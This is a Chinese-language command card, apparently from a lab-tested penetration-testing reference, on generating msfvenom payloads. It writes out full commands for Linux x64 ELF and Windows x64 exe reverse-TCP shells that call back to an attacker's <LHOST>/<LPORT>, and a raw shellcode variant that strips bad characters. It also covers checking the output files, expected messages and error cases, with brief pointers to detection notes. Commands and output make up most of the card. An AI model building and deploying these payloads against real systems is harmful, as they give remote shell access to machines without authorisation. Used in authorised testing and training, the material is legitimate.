# msfvenom 基础生成（R-MSF-09）

- 服务：msfvenom 载荷生成（Metasploit Framework） ｜ 端口：—（载荷回连参数为 `<LHOST>`/`<LPORT>`） ｜ 动作：生成 Linux ELF、Windows exe 与 raw 载荷并校验产物 ｜ 工具：`msfvenom`、`file`、`xxd` ｜ 适用系统与版本：Linux 攻击机（Kali Rolling）；msfvenom（Metasploit Framework 6.5.x，核对版本 6.5.7-dev） ｜ 前提：知道目标平台、架构、回连地址与端口 ｜ 占位符：`<LHOST>`、`<LPORT>`、`<OUTFILE>` ｜ 证据状态：靶场实测

## 生成 Linux ELF 反弹 shell

`msfvenom -p linux/x64/shell_reverse_tcp LHOST=<LHOST> LPORT=<LPORT> -f elf -o <OUTFILE>`
条件：目标为 Linux x64，已知回连地址与端口时使用。
作用：`-p` 指定载荷路径，`LHOST`/`LPORT` 为目标回连的地址端口，`-f elf` 指定输出格式，`-o` 指定输出文件。

## 生成 Windows exe

`msfvenom -p windows/x64/shell_reverse_tcp LHOST=<LHOST> LPORT=<LPORT> -f exe -o <OUTFILE>`
条件：目标为 Windows x64，需要反连到 handler 的可执行文件时使用。
作用：`-p` 指定 Windows x64 载荷，`-f exe` 输出 PE 可执行文件到 `<OUTFILE>`。

## 指定 badchars 与输出校验

`msfvenom -p linux/x64/shell_reverse_tcp LHOST=<LHOST> LPORT=<LPORT> -f raw -b '\x00' -o <OUTFILE>`
条件：需要纯机器码或要求避开特定字节时使用。
作用：`-f raw` 只输出机器码、不含文件头；`-b` 指定必须避免的字节，msfvenom 会自动选编码器。
`file <OUTFILE>`
条件：生成后核对产物格式与架构时使用。
作用：`file` 按魔数判定文件类型、架构与链接方式。
`xxd <OUTFILE> | head`
条件：需要看产物头部字节或嵌入字符串时使用。
作用：`xxd` 输出十六进制与 ASCII，`head` 只取前几行。

## 预期输出与失败分支

- 生成过程打印 `[-] No arch selected, selecting arch: x64 from the payload`、`No encoder specified, outputting raw payload`、`Payload size:`、`Final size of elf file:` 与 `Saved as: <OUTFILE>`（具体字节数随版本与选项变化）。
- `No arch selected, selecting arch: x64 from the payload` 是提示不是错误——平台/架构能从载荷名推断时无需显式 `-a`。
- `file <OUTFILE>` 对 ELF 产物输出形如 `ELF 64-bit LSB executable, x86-64, version 1 (SYSV), statically linked, no section header`；这是拼接的裸 ELF 桩，`file` 能识别但本地检查工具会显示无保护。
- `file <OUTFILE>` 对 exe 产物输出形如 `PE32+ executable for MS Windows 4.00 (GUI), x86-64` 并给出节数。
- `-f raw` 只输出机器码，可直接嵌入或作为载荷分析；坏字符是否真的清除要用脚本扫描，见 [msfvenom编码.md](msfvenom编码.md)。
- `Error: invalid payload: linux/x64/no_such`：载荷路径不存在，`msfvenom -l payloads` 查全名。
- 生成体积异常小：确认 `-f` 与载荷是否匹配；raw 载荷本来就很小。

## 对应检测观测

- 生成过程是本机操作；产物落盘和其后的执行观测见 [载荷检查.md](载荷检查.md) 与 [检测观测.md](../Shellcode命令卡/检测观测.md)。

## 来源与许可

- 命令与输出为 msfvenom（Metasploit Framework 6.5.x，核对版本 6.5.7-dev）靶场实测；选项来自 `msfvenom -h`；许可 BSD。
